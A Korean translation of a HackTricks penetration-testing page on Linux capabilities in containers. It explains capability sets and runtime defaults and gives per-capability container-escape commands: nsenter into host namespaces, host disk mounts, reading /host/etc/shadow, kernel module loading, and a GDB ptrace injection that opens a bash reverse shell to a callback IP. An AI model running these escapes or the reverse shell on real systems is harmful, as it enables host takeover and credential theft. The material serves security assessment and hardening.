# <span class="translation-source-anchor" id="linux-capabilities-in-containers"></span>컨테이너의 Linux 기능

{{#include ../../../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="overview"></span>개요

Linux 기능은 컨테이너 보안에서 가장 중요한 요소 중 하나입니다. 미묘하지만 근본적인 질문에 답해 주기 때문입니다. **컨테이너 안에서 "root"란 실제로 무엇을 의미할까요?** 일반적인 Linux 시스템에서는 UID 0이 역사적으로 매우 광범위한 권한 집합을 뜻했습니다. 최신 커널에서는 이 권한이 기능(capability)이라는 더 작은 단위로 나뉩니다. 프로세스는 root로 실행되더라도 관련 기능이 제거되었다면 여러 강력한 작업을 수행하지 못할 수 있습니다. <sup>[[1]](#references)</sup>

컨테이너는 이 차이에 크게 의존합니다. 호환성이나 단순성을 이유로 많은 워크로드가 여전히 컨테이너 내부에서 UID 0으로 실행됩니다. 기능을 제거하지 않으면 이는 너무 위험합니다. 기능을 제거하면 컨테이너화된 root 프로세스는 일반적인 컨테이너 내부 작업을 수행하면서도 더 민감한 커널 작업은 거부당할 수 있습니다. 따라서 컨테이너 셸에 `uid=0(root)`라고 표시된다고 해서 자동으로 "호스트 root"이거나 "광범위한 커널 권한"을 가졌다는 뜻은 아닙니다. 이 root 신원이 실제로 어느 정도의 권한을 갖는지는 기능 집합에 따라 달라집니다.

Linux 기능에 대한 전체 참조 자료와 다양한 악용 사례는 다음을 참조하세요:

{{#ref}}
../../../interesting-files-permissions/linux-capabilities.md
{{#endref}}

## <span class="translation-source-anchor" id="operation"></span>작동 방식

기능은 허용(permitted), 유효(effective), 상속(inheritable), 앰비언트(ambient), 바운딩(bounding) 집합 등 여러 집합으로 관리됩니다. 많은 컨테이너 평가에서 각 집합의 정확한 커널 의미보다 당장 중요한 것은 최종적으로 다음과 같은 실질적인 질문입니다: **이 프로세스가 지금 성공적으로 수행할 수 있는 권한 작업은 무엇이며, 앞으로 권한을 더 얻을 가능성은 무엇인가요?** <sup>[[1]](#references)</sup>

중요한 이유는 많은 탈출 기법이 실제로는 컨테이너 문제처럼 위장한 기능 문제이기 때문입니다. `CAP_SYS_ADMIN`이 있는 워크로드는 일반적인 컨테이너 root 프로세스가 건드려서는 안 되는 방대한 커널 기능에 접근할 수 있습니다. `CAP_NET_ADMIN`이 있는 워크로드는 호스트 네트워크 네임스페이스도 공유한다면 훨씬 더 위험해집니다. `CAP_SYS_PTRACE`가 있는 워크로드는 호스트 PID 공유를 통해 호스트 프로세스를 볼 수 있다면 훨씬 더 주의 깊게 살펴봐야 합니다. Docker 또는 Podman에서는 `--pid=host`로 표시될 수 있고, Kubernetes에서는 보통 `hostPID: true`로 표시됩니다.

즉, 기능 집합만 따로 떼어 평가할 수는 없습니다. 네임스페이스, seccomp, MAC 정책과 함께 살펴봐야 합니다.

## <span class="translation-source-anchor" id="lab"></span>실습

컨테이너 내부의 기능을 직접 확인하는 간단한 방법은 다음과 같습니다:

```bash
docker run --rm -it debian:stable-slim bash
apt-get update && apt-get install -y libcap2-bin
capsh --print
```

모든 기능을 추가한 컨테이너와 더 제한적인 컨테이너를 비교해 볼 수도 있습니다:

```bash
docker run --rm debian:stable-slim sh -c 'grep CapEff /proc/self/status'
docker run --rm --cap-add=ALL debian:stable-slim sh -c 'grep CapEff /proc/self/status'
```

좁은 범위로 권한을 추가하는 효과를 확인하려면, 모든 권한을 제거한 뒤 기능 하나만 다시 추가해 보세요:

```bash
docker run --rm --cap-drop=ALL --cap-add=NET_BIND_SERVICE debian:stable-slim sh -c 'grep CapEff /proc/self/status'
```

이런 작은 실험을 통해 런타임이 단순히 "privileged"라는 불리언 값을 켜고 끄는 것이 아님을 알 수 있습니다. 런타임은 프로세스가 실제로 사용할 수 있는 권한의 범위를 결정합니다.

## <span class="translation-source-anchor" id="high-risk-capabilities"></span>위험도가 높은 기능

기능이 **호스트가 관리하는 리소스**에 접근할 때에만 탈출 수단이 됩니다. 반복해서 나타나는 고위험 조합은 다음과 같습니다.

- **`CAP_SYS_ADMIN`** 과 호스트 PID, 블록 장치 또는 쓰기 가능한 커널 제어 경로의 조합입니다. 대상 마운트 네임스페이스에 참여하려면 `CAP_SYS_CHROOT`도 필요하며, 블록 기반 파일 시스템을 마운트하려면 초기 사용자 네임스페이스에서 `CAP_SYS_ADMIN`이 필요합니다.
- **`CAP_SYS_PTRACE`** 와 호스트 PID 가시성 및 연결 가능한 호스트 프로세스의 조합입니다. ptrace 인젝션에는 `CAP_SYS_ADMIN`이 필요하지 않습니다.
- **`CAP_DAC_OVERRIDE` 또는 `CAP_DAC_READ_SEARCH`** 와 접근 가능한 호스트 파일 시스템의 조합입니다. 이 기능들은 서로 다른 DAC 검사를 우회하지만 호스트 파일 시스템 뷰를 생성하지는 않습니다.
- 초기 사용자 네임스페이스의 **`CAP_SYS_MODULE`** 과 허용되는 커널 호환 모듈의 조합입니다. 일반적인 Linux 컨테이너는 노드 커널을 공유하지만, VM 또는 사용자 공간 커널 런타임은 이 경계를 바꿉니다.
- 초기 사용자 네임스페이스의 **`CAP_MKNOD`** 와 장치 cgroup이 이미 허용한 실제 호스트 장치의 조합입니다. 노드를 생성해도 장치 cgroup을 우회할 수는 없습니다.
- **`CAP_SYS_RAWIO`** 와 노출되어 사용할 수 있는 메모리, I/O 포트, PCI 또는 장치 제어 인터페이스의 조합입니다.
- 호스트를 재부팅하려면 **`CAP_SYS_BOOT`** 과 초기 PID 네임스페이스가 필요하며, 커널을 교체하려면 사용 가능하고 허용된 kexec 경로가 필요합니다.
- 노드의 네트워크 상태를 직접 제어하려면 호스트 네트워크 네임스페이스의 **`CAP_NET_ADMIN`** 이 필요합니다. **`CAP_NET_RAW`** 는 프로토콜별 탈출에 관여할 수 있지만, 원시 소켓만으로 노드 셸을 얻을 수는 없습니다.

`CAP_SYS_CHROOT`는 의도적으로 독립적인 탈출 기능 목록에 포함하지 않았습니다. 마운트 네임스페이스의 `setns()`에 필요할 수 있고, 이미 접근 가능한 호스트 트리를 더 쉽게 사용할 수 있게 해주지만, `chroot()`만으로는 해당 트리를 노출하거나 새로운 파일 시스템 권한을 부여하지 않습니다. 마찬가지로 `CAP_BPF`와 `CAP_PERFMON`은 강력한 원격 측정 기능과 커널 공격 표면을 제공하지만, 별도의 커널 결함이 없다면 일반적인 작업만으로 범용 컨테이너 탈출이 일어나지는 않습니다.

## <span class="translation-source-anchor" id="runtime-usage"></span>런타임 사용

Docker, Podman, containerd 기반 스택, CRI-O는 모두 기능 제어를 사용하지만 기본값과 관리 인터페이스는 서로 다릅니다. Docker에서는 `--cap-drop` 및 `--cap-add` 같은 플래그로 기능을 직접 설정합니다. Podman도 유사한 제어 기능을 제공하며, 추가 안전 계층으로 루트리스 실행과 함께 사용하는 경우가 많습니다. Kubernetes에서는 Pod 또는 컨테이너의 `securityContext`를 통해 기능 추가 및 제거를 설정하고, 하위 수준 런타임은 결과 집합을 OCI 런타임 구성에 반영합니다. LXC 및 Incus 같은 시스템 컨테이너 환경도 기능 제어를 사용하지만, 호스트와의 통합 범위가 더 넓어 운영자가 애플리케이션 컨테이너에서라면 그랬을 것보다 기본값을 더 쉽게 완화할 수 있습니다. <sup>[[2]](#references)</sup> <sup>[[3]](#references)</sup> <sup>[[4]](#references)</sup> <sup>[[5]](#references)</sup> <sup>[[6]](#references)</sup>

이 원칙은 모든 환경에 적용됩니다. 기술적으로 부여할 수 있는 기능이라고 해서 반드시 부여해야 하는 것은 아닙니다. 실제 사고의 상당수는 더 엄격한 설정에서 워크로드가 실패하자 팀이 급히 해결책을 찾아야 했고, 운영자가 단지 그 이유만으로 기능을 추가하면서 시작됩니다.

## <span class="translation-source-anchor" id="misconfigurations"></span>잘못된 구성

가장 명백한 실수는 Docker/Podman 방식 CLI에서 **`--cap-add=ALL`** 을 사용하는 것이지만, 이것만이 유일한 실수는 아닙니다. 실제로는 애플리케이션을 작동시키겠다는 이유로 네임스페이스, seccomp, 마운트에 미치는 영향을 제대로 이해하지 않은 채 `CAP_SYS_ADMIN` 같은 매우 강력한 기능을 하나나 둘 부여하는 경우가 더 흔한 문제입니다. 또 다른 흔한 실패 유형은 추가 기능을 호스트 네임스페이스 공유와 함께 사용하는 것입니다. Docker나 Podman에서는 `--pid=host`, `--network=host`, `--userns=host`와 같은 설정으로 나타날 수 있으며, Kubernetes에서는 보통 `hostPID: true` 또는 `hostNetwork: true`와 같은 워크로드 설정으로 이에 상응하는 노출이 발생합니다. 이러한 조합은 각각 해당 기능이 실제로 영향을 미칠 수 있는 범위를 바꿉니다.

워크로드가 완전히 `--privileged` 상태가 아니므로 여전히 의미 있는 제한을 받고 있다고 관리자가 생각하는 경우도 흔합니다. 때로는 맞는 말이지만, 실질적인 보안 상태가 이미 privileged에 충분히 가까워져 운영상 그 구분이 의미 없어지는 경우도 있습니다.

## <span class="translation-source-anchor" id="abuse"></span>악용

유효 권한 집합, 사용자 네임스페이스 매핑, seccomp 상태, 네임스페이스, 마운트, 장치를 기록하는 것부터 시작하세요. 이러한 맥락 없이 기능 이름만으로는 탈출이 가능하다고 입증할 수 없습니다:

```bash
capsh --print
grep -E 'Cap(Inh|Prm|Eff|Bnd|Amb)|Seccomp|NoNewPrivs' /proc/self/status
cat /proc/self/uid_map /proc/self/gid_map
ls -l /proc/self/ns
findmnt
```

### <span class="translation-source-anchor" id="cap_sys_admin-namespaces-and-block-devices"></span>`CAP_SYS_ADMIN`: 네임스페이스 및 블록 장치

호스트 PID를 볼 수 있는 상태에서 `CAP_SYS_ADMIN`을 사용하면 호스트 네임스페이스에 진입할 수 있습니다. 마운트 네임스페이스 작업에는 호출자의 사용자 네임스페이스에서 `CAP_SYS_CHROOT`도 필요합니다.

**기능 및 격리 설정 확인:**

```bash
capsh --print | grep -E 'cap_sys_admin|cap_sys_chroot'
grep -E 'CapEff|Seccomp|NoNewPrivs' /proc/self/status
cat /proc/self/uid_map /proc/self/gid_map
```

**대상 열거:** 컨테이너/Pod 구성이나 명확하게 식별되는 호스트 프로세스 목록을 통해 호스트 PID 공유 여부를 확인한 다음 대상 네임스페이스를 살펴보세요. 비공개 PID 네임스페이스에도 로컬 PID 1이 존재하므로, PID 1이 있다는 사실만으로 호스트 PID가 공유된다고 입증되지는 않습니다.

```bash
ps -eo pid,user,comm,args
target_pid=1
tr '\0' ' ' <"/proc/${target_pid}/cmdline"; echo
ls -l "/proc/${target_pid}/ns/"{mnt,pid,net,ipc,uts,user}
```

**네임스페이스 경로 악용:**

```bash
nsenter --target 1 --mount --uts --ipc --net --pid -- /bin/sh
id
findmnt /
```

대상을 소유한 사용자 네임스페이스에서 기능 검사가 통과해야 합니다. `--pid=host` 또는 Kubernetes의 `hostPID: true`는 가시성을 제공할 뿐, 기능을 제공하지는 않습니다.

블록 장치를 이용하는 대안 경로에서는 후보를 **열거**한 다음, 검증된 후보를 먼저 읽기 전용으로 마운트하여 접근 가능한 파일시스템을 **악용**합니다:

```bash
lsblk -o NAME,PATH,TYPE,SIZE,FSTYPE,MOUNTPOINTS
node_root_device=/dev/vda1  # Replace with the validated candidate.
mkdir -p /mnt/hostdisk
mount -o ro "${node_root_device}" /mnt/hostdisk
cat /mnt/hostdisk/etc/hostname
umount /mnt/hostdisk
```

장치 노드가 존재해야 하고 장치 cgroup이 해당 장치를 허용해야 하며, 블록 파일시스템을 마운트하려면 초기 사용자 네임스페이스에서 `CAP_SYS_ADMIN`이 필요합니다. 이미 `/host`에 바인드 마운트된 호스트 루트는 `CAP_SYS_ADMIN` **없이도** 호스트에 접근할 수 있는 상태입니다. `chroot /host`는 편의 기능일 뿐이며, 별도로 `CAP_SYS_CHROOT`가 필요합니다.

### <span class="translation-source-anchor" id="reachable-host-root-direct-filesystem-execution"></span>접근 가능한 호스트 루트: 직접 파일시스템 실행

호스트 루트가 이미 `/host`에 마운트되어 있다면 먼저 마운트를 확인한 다음 기존 접근 권한을 직접 사용하세요. 이 경로에는 `CAP_SYS_ADMIN`이 필요하지 않습니다:

```bash
findmnt -T /host -o TARGET,SOURCE,FSTYPE,OPTIONS
ls -la /host
chroot /host /bin/bash
```

`chroot()`를 사용할 수 없더라도 호스트 바이너리가 컨테이너의 아키텍처 및 로더와 호환되면, 마운트된 트리를 통해 직접 호출할 수 있는 경우가 많습니다:

```bash
/host/bin/bash -p
export PATH=/host/usr/sbin:/host/usr/bin:/host/sbin:/host/bin:$PATH
```

`/host` 아래에서 직접 읽고 쓰는 것만으로도 이미 호스트 파일시스템이 침해된 상태입니다. `chroot()`를 사용하거나 호스트 바이너리를 실행하면 접근이 더 편리해질 뿐입니다. 어느 쪽도 호스트 마운트를 생성하거나 읽기 전용 마운트 또는 MAC 정책을 우회하지는 않습니다.

### <span class="translation-source-anchor" id="cap_sys_ptrace-host-process-injection"></span>`CAP_SYS_PTRACE`: 호스트 프로세스 인젝션

호스트 PID를 볼 수 있고 대상의 사용자 네임스페이스에서 `CAP_SYS_PTRACE`를 보유한 경우, GDB를 사용해 승인된 호스트 프로세스가 `system()`을 호출하도록 할 수 있습니다. `CAP_SYS_ADMIN`은 필요하지 않습니다.

**기능 및 연결 제어 확인:**

```bash
capsh --print | grep cap_sys_ptrace
grep -E 'CapEff|Seccomp|NoNewPrivs' /proc/self/status
cat /proc/self/uid_map
cat /proc/sys/kernel/yama/ptrace_scope 2>/dev/null
```

**폐기 가능한 대상 열거 및 선택:** 구성이나 명확하게 식별되는 노드 프로세스 목록을 통해 호스트 PID 공유 여부를 확인하세요. PID 1이나 중요한 데몬은 절대 선택하지 마세요.

```bash
ps -eo pid,user,comm,args
target_pid=<approved-lab-process-pid>
readlink "/proc/${target_pid}/exe"
grep -E '^(Name|Uid|Gid|TracerPid|NoNewPrivs|Seccomp):' \
  "/proc/${target_pid}/status"
```

**선택한 프로세스 악용:**

```bash
# On a reachable assessment system:
nc -lvnp 4444

# In the container:
callback_ip=192.0.2.10
callback_port=4444
gdb -q -nx -batch -p "${target_pid}" \
  -ex "call (int) system(\"bash -c 'bash -i >& /dev/tcp/${callback_ip}/${callback_port} 0>&1'\")" \
  -ex detach
```

대상 프로세스에 연결할 수 있어야 하며, 사용 가능한 `system()` 심볼과 Bash 페이로드 경로가 있어야 합니다. Yama, 덤프 불가 상태, seccomp, 사용자 네임스페이스, MAC 정책이 공격 체인을 차단할 수 있습니다. GDB는 연결된 동안 대상 프로세스를 멈추므로, 폐기 가능한 실험용 프로세스에서만 사용하세요.

### <span class="translation-source-anchor" id="cap_dac_override-and-cap_dac_read_search-protected-host-files"></span>`CAP_DAC_OVERRIDE` 및 `CAP_DAC_READ_SEARCH`: 보호된 호스트 파일

이러한 기능만으로는 호스트 파일 시스템에 접근할 수 없습니다. `/host`가 이미 호스트 마운트라면, `CAP_DAC_READ_SEARCH`로 읽기/검색 DAC 검사를 우회할 수 있고 `CAP_DAC_OVERRIDE`로 일반 쓰기 검사도 추가로 우회할 수 있습니다:

**기능 확인:**

```bash
capsh --print | grep -E 'cap_dac_override|cap_dac_read_search'
grep -E 'CapEff|Seccomp|NoNewPrivs' /proc/self/status
```

**노출된 호스트 파일 시스템과 대상 권한 열거:**

```bash
findmnt -T /host -o TARGET,SOURCE,FSTYPE,OPTIONS
stat -c 'owner=%u:%g mode=%A path=%n' \
  /host/etc/shadow /host/root /host/var/lib/kubelet 2>/dev/null
find /host/var/lib/kubelet -maxdepth 3 -type f -readable -ls 2>/dev/null | head
```

폐기 가능한 실험 환경에서 **읽기 및 쓰기 우회 기능을 시험하세요** :

```bash
head -n 1 /host/etc/shadow
printf 'DAC proof from uid=%s\n' "$(id -u)" >/host/root/ht-dac-proof
rm /host/root/ht-dac-proof
```

읽기 전용 마운트와 LSM 규칙은 여전히 적용됩니다. `CAP_DAC_READ_SEARCH`는 `open_by_handle_at()`도 허용하지만, Shocker와 같은 탈출 공격에는 추가로 동일한 기반 파일 시스템의 마운트 파일 디스크립터, 유효하거나 찾아낼 수 있는 핸들, 호환되는 파일 시스템/저장소 구성, 그리고 런타임이나 LSM의 차단이 없어야 합니다. 유효하거나 찾아낼 수 있는 핸들, 호환되는 파일 시스템/저장소 구성, 그리고 런타임이나 LSM의 차단이 없어야 합니다. 이 기능은 마운트 네임스페이스 바깥의 모든 파일 시스템에 임의로 접근할 수 있게 해 주지는 않습니다.

### <span class="translation-source-anchor" id="cap_sys_module-shared-kernel-execution"></span>`CAP_SYS_MODULE`: 공유 커널에서 코드 실행

일반적인 Linux 컨테이너에서는 허용된 모듈이 공유 호스트 커널에서 실행됩니다.

**기능 및 사용자 네임스페이스 범위 확인:**

```bash
capsh --print | grep cap_sys_module
grep -E 'CapEff|Seccomp|NoNewPrivs' /proc/self/status
cat /proc/self/uid_map
```

**모듈 로드에 필요한 전제 조건 열거:**

```bash
uname -r
cat /proc/sys/kernel/modules_disabled
cat /sys/kernel/security/lockdown 2>/dev/null
grep -E 'CONFIG_MODULES=|CONFIG_MODULE_SIG(_FORCE)?=' \
  "/boot/config-$(uname -r)" 2>/dev/null
modinfo /lab/ht-proof.ko
```

**폐기 가능한 노드에서 호환되며 사전 검토된 증명 모듈만 사용해 악용하세요:**

```bash
insmod /lab/ht-proof.ko
grep '^ht_proof ' /proc/modules
rmmod ht_proof
```

초기 사용자 네임스페이스에서 해당 기능이 유효해야 합니다. 커널 버전 및 구성, 모듈 서명, 잠금 모드, seccomp, LSM 정책이 모듈 로드를 허용해야 합니다. Kata, gVisor, Hyper-V 격리와 같은 런타임은 워크로드가 도달하는 커널 경계를 바꿉니다.

### <span class="translation-source-anchor" id="cap_mknod-create-a-permitted-device-handle"></span>`CAP_MKNOD`: 허용된 장치 핸들 생성

`CAP_MKNOD`는 장치 노드를 만들지만 장치 cgroup을 우회하지는 않습니다. 장치 생성은 네임스페이스의 적용을 받지 않으므로, 초기 사용자 네임스페이스에서 이 기능이 유효해야 합니다.

**기능 및 사용자 네임스페이스 범위 확인:**

```bash
capsh --print | grep cap_mknod
grep -E 'CapEff|Seccomp|NoNewPrivs' /proc/self/status
cat /proc/self/uid_map
```

**실제 장치, major/minor 번호, 표시되는 cgroup v1 허용 목록 열거:**

```bash
lsblk -o NAME,PATH,TYPE,SIZE,FSTYPE,MOUNTPOINTS 2>/dev/null
for device_file in /sys/class/block/*/dev; do
  printf '%s %s\n' "${device_file}" "$(cat "${device_file}")"
done
cat /sys/fs/cgroup/devices/devices.list 2>/dev/null
```

**검증된 ext 계열 후보를 읽기 전용으로 악용:**

```bash
node_block_name=vda1                       # Replace with the validated candidate.
device_numbers=$(cat "/sys/class/block/${node_block_name}/dev")
device_major=${device_numbers%:*}
device_minor=${device_numbers#*:}
mknod /dev/ht-node-root b "${device_major}" "${device_minor}"
debugfs -R 'cat /etc/hostname' /dev/ht-node-root
rm /dev/ht-node-root
```

다른 파일 시스템에는 그에 맞는 읽기 전용 도구가 필요하며, 장치 마운트에는 `CAP_SYS_ADMIN`도 필요합니다. 생성된 노드를 열 때 `Operation not permitted` 오류가 발생한다면 대개 장치 cgroup이 여전히 접근을 차단하고 있다는 뜻입니다. cgroup v2에서는 장치 접근이 보통 BPF로 적용되며 `devices.list` 파일이 없으므로, 열기 성공 여부가 결정적인 검사입니다.

### <span class="translation-source-anchor" id="cap_sys_rawio-exposed-raw-io-interface"></span>`CAP_SYS_RAWIO`: 노출된 원시 I/O 인터페이스

범용으로 사용할 수 있는 이식 가능한 페이로드는 없습니다. 유효한 주소와 효과는 하드웨어 및 커널 구성에 따라 달라집니다.

**기능 및 사용자 네임스페이스 범위를 확인하세요:**

```bash
capsh --print | grep cap_sys_rawio
grep -E 'CapEff|Seccomp|NoNewPrivs' /proc/self/status
cat /proc/self/uid_map
```

**노출된 원시 인터페이스, 하드웨어 및 드라이버를 열거하세요:**

```bash
ls -l /dev/mem /dev/port 2>/dev/null
lspci -nnk 2>/dev/null
find /sys/bus/pci/devices -maxdepth 2 -name 'resource*' -ls 2>/dev/null
```

**식별된 장치와 주소 범위에 대해 승인된 검증 절차가 있을 때만 악용하세요.** `/dev/mem`이 실습에서 승인된 인터페이스라면, 이 템플릿으로 내용을 출력하지 않고 노드 메모리 노출을 검증할 수 있습니다:

```bash
approved_physical_address=<lab-provided-decimal-address>
approved_byte_count=<lab-provided-size>
dd if=/dev/mem of=/tmp/ht-rawio-proof.bin bs=1 \
  skip="${approved_physical_address}" count="${approved_byte_count}" status=none
wc -c /tmp/ht-rawio-proof.bin
sha256sum /tmp/ht-rawio-proof.bin
rm /tmp/ht-rawio-proof.bin
```

일부 MMIO 영역을 읽으면 부작용이 생길 수 있으므로 주소는 실습용 하드웨어 맵에서 가져와야 합니다. 일반적인 메모리 쓰기 명령은 오해를 불러일으키고 안전하지 않습니다. 같은 주소라도 한 시스템에서는 무해하지만 다른 시스템에서는 하드웨어나 커널 메모리를 제어할 수 있습니다. 장치 cgroup, 파일 시스템 권한, 엄격한 `/dev/mem` 제한, 커널 잠금, 가상화 및 LSM 정책은 대개 유용한 접근을 차단합니다.

### <span class="translation-source-anchor" id="cap_sys_boot-namespace-reboot-or-kernel-replacement"></span>`CAP_SYS_BOOT`: 네임스페이스 재부팅 또는 커널 교체

전용 PID 네임스페이스에서 `reboot()`은 호스트를 재부팅하는 대신 해당 네임스페이스의 init 프로세스를 종료합니다. 따라서 호스트 재부팅에 영향을 주려면 일반적으로 호스트 PID 공유를 통해 초기 PID 네임스페이스에 접근해야 합니다. kexec 경로에는 호환되는 커널 이미지와 허용적인 잠금/서명 정책도 필요합니다:

**기능을 확인하세요:**

```bash
capsh --print | grep cap_sys_boot
grep -E 'CapEff|Seccomp|NoNewPrivs' /proc/self/status
cat /proc/self/uid_map
```

**PID 네임스페이스와 kexec의 전제 조건을 열거하세요:** 워크로드 구성에서 호스트 PID 공유 여부를 확인하세요. PID 네임스페이스 링크만으로는 해당 네임스페이스가 노드의 초기 네임스페이스인지 알 수 없습니다.

```bash
ps -p 1 -o pid,user,comm,args
readlink /proc/self/ns/pid
command -v kexec 2>/dev/null
cat /sys/kernel/security/lockdown 2>/dev/null
```

**일회용 실습 노드를 재부팅하는 것이 명시된 연습일 때만 악용하세요:**

```bash
sync
reboot -f
```

기능을 입증하기 위해 공유 노드에서 해당 명령을 실행하거나 커널을 로드하지 마세요. 전용 PID 네임스페이스에서는 해당 네임스페이스의 init 프로세스만 종료되며 호스트에 미치는 영향을 입증하지 못합니다.

### <span class="translation-source-anchor" id="cap_net_admin-and-cap_net_raw-host-network-paths"></span>`CAP_NET_ADMIN` 및 `CAP_NET_RAW`: 호스트 네트워크 경로

`CAP_NET_ADMIN`은 현재 네트워크 네임스페이스에만 영향을 줍니다.

**기능과 격리 설정을 확인하세요:**

```bash
capsh --print | grep -E 'cap_net_admin|cap_net_raw'
grep -E 'CapEff|Seccomp|NoNewPrivs' /proc/self/status
```

**현재 네트워크를 열거하고 워크로드 구성에서 호스트 네트워킹을 확인하세요:**

```bash
readlink /proc/self/ns/net
ip -brief address
ip route
nft list ruleset 2>/dev/null || iptables-save 2>/dev/null
```

**`CAP_NET_ADMIN`을 되돌릴 수 있는 방식으로 테스트하세요:** 호스트 네트워킹을 사용하면 임시 인터페이스는 노드 인터페이스가 됩니다.

```bash
ip link add ht-net-admin-proof type dummy
ip addr add 192.0.2.1/32 dev ht-net-admin-proof
ip link set ht-net-admin-proof up
ip -brief addr show ht-net-admin-proof
ip link delete ht-net-admin-proof
```

`CAP_NET_RAW`는 RAW 및 PACKET 소켓을 허용하지만 일반적인 호스트 셸을 제공하지는 않습니다. 문서화된 GCE 체인을 **열거**하려면 메타데이터 경로를 확인하고 평문 게스트 에이전트 트래픽을 관찰할 수 있는지 캡처하세요:

```bash
ip route get 169.254.169.254
tcpdump -ni any -c 20 'host 169.254.169.254'
```

전제 조건이 일치하면 [GCP - 네트워크 Docker 탈출](https://cloud.hacktricks.wiki/en/pentesting-cloud/gcp-security/gcp-privilege-escalation/gcp-network-docker-escape.html)에 문서화된 환경별 체인을 **악용**하세요: 요청과 시퀀스 상태를 캡처하고, SSH 키가 포함된 위조 메타데이터 응답을 주입한 다음, 호스트 접근을 검증합니다. 이 체인에는 루트 권한, 호스트 네트워킹, `CAP_NET_ADMIN`, `CAP_NET_RAW`, 평문 GCE 메타데이터 트래픽, 그리고 경쟁 상태를 노릴 수 있는 게스트 에이전트 요청이 필요했습니다. 최신 전송 방식이나 에이전트 동작은 이를 무력화할 수 있습니다.

### <span class="translation-source-anchor" id="local-origin-restrictions-and-interface-addresses"></span>로컬 출처 제한 및 인터페이스 주소

리스너는 출발지 주소가 `127.0.0.1`인 연결을 거부하면서도 같은 네트워크 네임스페이스에 할당된 다른 주소는 간과할 수 있습니다. 해당 인터페이스에서 리스너에 접근할 수 있다면, 루프백 연결과 기존 비루프백 로컬 주소에 바인딩한 연결을 비교하세요. `CAP_NET_ADMIN`으로 현재 네임스페이스에서 인터페이스 구성을 변경할 수 있지만, 적절한 주소가 이미 할당되어 있다면 변경할 필요는 없습니다. 일반 TCP 연결에는 `CAP_NET_RAW`가 필요하지 않습니다. 이는 소스 주소 분류 실패이지, 컨테이너 탈출이나 애플리케이션이 권한이 필요한 요청을 승인한다는 증거가 아닙니다.<sup>[[1]](#references)[[7]](#references)</sup>

WebSocket 리스너의 경우, 유효한 HTTP `101 Switching Protocols` 응답은 초기 핸드셰이크가 완료되었음을 나타냅니다. 이후 애플리케이션 수준의 오류는 연결이 핸들러에 도달했음을 보여줄 수 있습니다. 두 응답 모두 인증이나 요청한 작업이 성공했음을 입증하지는 않습니다.<sup>[[8]](#references)</sup>

## <span class="translation-source-anchor" id="checks"></span>점검

기능 검사만으로 원시 값을 덤프하는 데 그치지 않고, 프로세스에 현재 네임스페이스 및 마운트 구성이 위험해질 만큼 충분한 권한이 있는지 파악해야 합니다.

```bash
capsh --print                    # Human-readable capability sets and securebits
grep '^Cap' /proc/self/status    # Raw kernel capability bitmasks
```

여기서 주목할 점:

- `capsh --print`는 `cap_sys_admin`, `cap_sys_ptrace`, `cap_net_admin` 또는 `cap_sys_module`과 같은 고위험 기능을 쉽게 확인할 수 있는 방법입니다.
- `/proc/self/status`의 `CapEff` 행은 다른 집합에서 사용 가능할 수도 있는 기능이 아니라, 현재 실제로 효력이 있는 기능을 보여줍니다.
- 컨테이너가 호스트의 PID, 네트워크 또는 사용자 네임스페이스도 공유하거나 호스트 마운트에 쓰기 권한이 있다면 기능 덤프는 훨씬 더 중요해집니다.

원시 기능 정보를 수집한 다음 단계는 이를 해석하는 것입니다. 프로세스가 루트 권한으로 실행되는지, 사용자 네임스페이스가 활성화되어 있는지, 호스트 네임스페이스를 공유하는지, seccomp가 적용되고 있는지, AppArmor 또는 SELinux가 여전히 프로세스를 제한하는지 확인하세요. 기능 집합만으로 모든 것을 설명할 수는 없지만, 겉보기에는 같은 출발점인데도 한 컨테이너 탈출은 성공하고 다른 탈출은 실패하는 이유를 설명해 주는 경우가 많습니다.

## <span class="translation-source-anchor" id="runtime-defaults"></span>런타임 기본값

| 런타임 / 플랫폼 | 기본 상태 | 기본 동작 | 흔히 수동으로 약화하는 방법 |
| --- | --- | --- | --- |
| Docker Engine | 기본적으로 축소된 기능 집합 | Docker는 기본 허용 목록에 포함된 기능만 유지하고 나머지는 제거합니다. | `--cap-add=<cap>`, `--cap-drop=<cap>`, `--cap-add=ALL`, `--privileged` |
| Podman | 기본적으로 축소된 기능 집합 | Podman 컨테이너는 기본적으로 비특권 상태이며 축소된 기능 모델을 사용합니다. | `--cap-add=<cap>`, `--cap-drop=<cap>`, `--privileged` |
| Kubernetes | 변경하지 않는 한 런타임 기본값을 상속합니다. | `securityContext.capabilities`가 지정되지 않으면 컨테이너는 런타임의 기본 기능 집합을 사용합니다 | `securityContext.capabilities.add`를 사용하면서 `drop: [\"ALL\"]`, `privileged: true`는 설정하지 않음 |
| Kubernetes에서의 containerd / CRI-O | 일반적으로 런타임 기본값 | 실효 기능 집합은 런타임과 Pod 사양에 따라 달라집니다 | Kubernetes 행과 동일합니다. OCI/CRI를 직접 구성하면 기능을 명시적으로 추가할 수도 있습니다 |

Kubernetes에서 중요한 점은 API가 보편적인 기본 기능 집합 하나를 정의하지 않는다는 것입니다. Pod에서 기능을 추가하거나 삭제하지 않으면 워크로드는 해당 노드의 런타임 기본값을 상속합니다.

{{#include ../../../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="references"></span>참고 자료

- [1] [capabilities(7) - Linux 매뉴얼 페이지](https://man7.org/linux/man-pages/man7/capabilities.7.html)
- [2] [Open Container Initiative - Linux 컨테이너 구성](https://github.com/opencontainers/runtime-spec/blob/main/config-linux.md#process)
- [3] [Docker Docs - Runtime privilege and Linux capabilities](https://docs.docker.com/engine/containers/run/#runtime-privilege-and-linux-capabilities)
- [4] [Kubernetes 문서 - 컨테이너의 기능 설정](https://kubernetes.io/docs/tasks/configure-pod-container/security-context/#set-capabilities-for-a-container)
- [5] [Podman 문서 - `--cap-add` 및 `--cap-drop`](https://docs.podman.io/en/latest/markdown/podman-run.1.html#cap-add-capability)
- [6] [Incus 문서 - 보안](https://linuxcontainers.org/incus/docs/main/explanation/security/)
- [7] [ip(7) - Linux IPv4 프로토콜 구현](https://man7.org/linux/man-pages/man7/ip.7.html)
- [8] [RFC 6455 - WebSocket 프로토콜](https://www.rfc-editor.org/rfc/rfc6455.html)
